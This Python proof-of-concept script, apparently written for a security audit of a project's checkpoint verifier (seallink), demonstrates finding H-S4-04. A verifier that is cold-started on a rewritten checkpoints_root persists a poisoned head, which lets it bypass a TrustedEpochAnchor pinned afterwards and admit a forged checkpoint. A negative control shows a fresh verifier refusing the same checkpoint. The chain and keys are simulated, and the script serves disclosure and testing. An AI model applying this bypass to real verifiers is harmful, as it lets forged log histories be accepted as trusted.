#!/usr/bin/env python3
"""PoC for H-S4-04 (Class I — HIGH): Cold-Started Poisoned prev_head (max_seq > TEA.seq)
Completely Bypasses Subsequently-Pinned TrustedEpochAnchor.

Normative Citations:
  - spec/SPEC-05-contracts-and-credentials.md §6 item 1(2) (line 157):
      "The UTXO/handover walk MUST actually encounter the configured TrustedEpochAnchor"
  - spec/SPEC-05-contracts-and-credentials.md §6 item 1(3) (line 158):
      waives RFC 9162 continuity when superseded by persisted `journal.log_heads[log_id]` (`max_seq > anchor.seq`)
  - tools/seallink_verifier.py:
      - _verify_0x14_utxo_chain (L11395): `ex_head["max_seq"] > anc_stop_seq` sets `anc_head_compat = True`,
        short-circuiting at `ex_head` WITHOUT encountering `TEA.checkpoint_txid`!
      - verify_log_checkpoint (L12171): `and ex_head_live_seq < int(trusted_epoch_anchor["seq"])` skips ALL
        RFC 9162 inclusion & consistency proofs against `TEA`!

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. Log L0 confirms honest seq=1, 2, 3 (tx_1..tx_3). At seq=4 (tx_4_evil), dishonest operator REWRITES
     `checkpoints_root` (replacing C_3 with C_3_FAKE, completely erasing honest cp_3!) and advances to
     seq=5 (tx_5_evil).
  2. Verifier cold-starts WITHOUT TEA pinned yet, verifies `cp_5_evil` (cold start only walks UTXO spine,
     cannot check historical `checkpoints_root`), and persists `prev_head` at `max_seq = 5` (with
     poisoned `checkpoints_root_5_evil` that does NOT contain honest cp_3!).
  3. Operator/admin now pins `TrustedEpochAnchor` = `TEA(L0, seq=3, checkpoint_state_id=sid_3_honest,
     checkpoints_root=cr_3_honest)`.
  4. POSITIVE EXPLOIT: Calling `verify_log_checkpoint(cp_6_evil, tx_6_evil, chain, journal=j,
     trusted_epoch_anchor=tea)` (with `cp_6_evil` extending the rewritten tree that STILL omits `TEA`!)
     returns **ADMIT** and advances `journal.log_heads[L0]` to `max_seq = 6` — completely bypassing `TEA`!
  5. NEGATIVE CONTROL: A fresh verifier with the exact same `trusted_epoch_anchor = tea` (no poisoned
     `prev_head`) REFUSES `cp_6_evil` with `CHAIN_FRAME_INVALID` because `cp_6_evil.checkpoints_root`
     cannot produce valid RFC 9162 inclusion/consistency proofs from `TEA`!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-04:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-04-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)], "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    ch = _make_chain()

    iss_own = _kp("iss-owner")
    iss_cred = _kp("iss-cred")
    seal_k = _kp("log-seal")
    iss_reg = {"txid": _h32("iss-reg"), "vout": 0}
    rec_iss = make_name_history("id/uni", iss_reg, iss_own["owner_pol"], {"link": {"cred": iss_cred["xonly"]}}, first_height=748000, update_height=748500)
    for u in rec_iss["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = ch["block_times"][str(uh)]
    ch["names"]["id/uni"] = rec_iss

    iss_pin = {
        "name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [iss_cred["xonly"]]},
    }

    gen_tx = _h32("l0-gen")
    _add_tx(ch, gen_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}})
    gen_op = {"txid": gen_tx, "vout": 0}
    l0 = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, gen_op)

    def _anchor(seq: int, h: int, prev_op: dict[str, Any], prev_sid: str | None, croot: str, tid: str) -> tuple[dict[str, Any], str]:
        cp_p: dict[str, Any] = {
            "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": croot,
            "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
            "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": l0, "network": "main",
            "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": prev_op,
            "role": "cred", "seq": seq, "terminal": False,
            "type": "seallink-log-checkpoint/1",
        }
        if prev_sid is not None:
            cp_p["prev_checkpoint_id"] = prev_sid
        env = sl.sign_envelope(cp_p, [iss_cred["sk"]])
        assert validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", env) is None
        _add_tx(
            ch, tid, h,
            {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(env)).hex(), "value_sat": 0},
             "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}},
            inputs=[_w_in(ch, prev_op["txid"], prev_op["vout"], seal_k)],
        )
        ch["txs"][prev_op["txid"]]["outputs"][str(prev_op["vout"])]["spent_by_txid"] = tid
        return env, sl.checkpoint_state_id(cp_p)

    # Honest seq=1, 2, 3
    tx1, tx2, tx3 = _h32("tx1"), _h32("tx2"), _h32("tx3")
    cp1, sid1 = _anchor(1, 749001, gen_op, None, sl.EMPTY_CHECKPOINTS_ROOT, tx1)
    c1 = sl.ckpt_leaf(1, sid1)
    cp2, sid2 = _anchor(2, 749002, {"txid": tx1, "vout": 1}, sid1, sl.rfc9162_mth([c1]).hex(), tx2)
    c2 = sl.ckpt_leaf(2, sid2)
    cp3, sid3 = _anchor(3, 749003, {"txid": tx2, "vout": 1}, sid2, sl.rfc9162_mth([c1, c2]).hex(), tx3)
    c3_honest = sl.ckpt_leaf(3, sid3)

    # Dishonest operator rewrites checkpoints_root from seq=4 onwards, replacing c3_honest with c3_fake!
    c3_fake = sl.ckpt_leaf(3, _h32("FAKE-SID-3"))
    evil_leaves_4 = [c1, c2, c3_fake]
    tx4 = _h32("tx4-evil")
    cp4, sid4 = _anchor(4, 749004, {"txid": tx3, "vout": 1}, sid3, sl.rfc9162_mth(evil_leaves_4).hex(), tx4)
    c4_evil = sl.ckpt_leaf(4, sid4)

    evil_leaves_5 = [c1, c2, c3_fake, c4_evil]  # tree_size = 4 (power of two -> cold-start persists tracked peaks!)
    tx5 = _h32("tx5-evil")
    cp5, sid5 = _anchor(5, 749005, {"txid": tx4, "vout": 1}, sid4, sl.rfc9162_mth(evil_leaves_5).hex(), tx5)
    c5_evil = sl.ckpt_leaf(5, sid5)

    # Step 1: Verifier cold-starts on cp5 BEFORE TEA is configured!
    j = FencedJournal(_h32("j-s4-04"), chain_scope=("main", GENESIS))
    res_cold_5 = v.verify_log_checkpoint(cp5, tx5, _clean_ch(ch), journal=j)
    assert res_cold_5.verdict == "ADMIT", f"Cold start on cp5 failed: {res_cold_5}"
    assert j.log_heads[l0]["max_seq"] == 5

    # Step 2: Advance L0 to cp6 (still built on evil_leaves omitting c3_honest!)
    evil_leaves_6 = [c1, c2, c3_fake, c4_evil, c5_evil]
    tx6 = _h32("tx6-evil")
    cp6, _ = _anchor(6, 749006, {"txid": tx5, "vout": 1}, sid5, sl.rfc9162_mth(evil_leaves_6).hex(), tx6)

    # Step 3: Admin now pins TrustedEpochAnchor at honest cp3 (seq=3 < prev_head.max_seq=5)!
    tea = {
        "checkpoint_state_id": sid3,
        "checkpoint_txid": tx3,
        "checkpoints_root": cp3["payload"]["checkpoints_root"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": gen_op,
        "issuer_name": "id/uni",
        "issuer_registration": iss_reg,
        "log_id": l0,
        "log_root_height": 749001,
        "next_log_policy": seal_k["owner_pol"],
        "next_log_vout": 1,
        "root_log_id": l0,
        "seq": 3,
        "terminal": False,
    }
    assert validate_against_schema("schemas/log.schema.json#/$defs/TrustedEpochAnchor", tea) is None

    # Sanity check: c3_honest is genuinely NOT in cp6.checkpoints_root!
    fake_inc = sl.rfc9162_inclusion_proof(evil_leaves_6, 2)
    assert not sl.rfc9162_verify_inclusion(
        c3_honest, fake_inc["leaf_index"], fake_inc["tree_size"], fake_inc["hashes"], cp6["payload"]["checkpoints_root"]
    ), "cp6 genuinely omits honest TEA leaf c3_honest"

    # POSITIVE EXPLOIT: Warm verifier with poisoned prev_head (max_seq=5) ADMITS cp6 under pinned TEA!
    res_exploit = v.verify_log_checkpoint(cp6, tx6, _clean_ch(ch), journal=j, trusted_epoch_anchor=tea)
    assert res_exploit.verdict == "ADMIT", f"Expected exploit ADMIT bypassing TEA, got {res_exploit}"
    assert j.log_heads[l0]["max_seq"] == 6

    # NEGATIVE CONTROL: Fresh verifier with the exact same TEA (no poisoned prev_head) REFUSES cp6!
    res_neg = v.verify_log_checkpoint(
        cp6, tx6, _clean_ch(ch), trusted_epoch_anchor=tea,
        head_inclusion_proof=fake_inc,
        head_consistency_proof=sl.rfc9162_consistency_proof(evil_leaves_6, 2, 5),
    )
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "CHAIN_FRAME_INVALID", res_neg

    print("PASS H-S4-04 (Class I HIGH): Cold-started poisoned prev_head (max_seq=5, rewritten checkpoints_root "
          "erasing cp_3) bypassed subsequently-pinned TEA (seq=3) and ADMITTED cp_6 in tools/seallink_verifier.py, "
          "whereas fresh verifier with identical TEA refused CHAIN_FRAME_INVALID.")


if __name__ == "__main__":
    main()
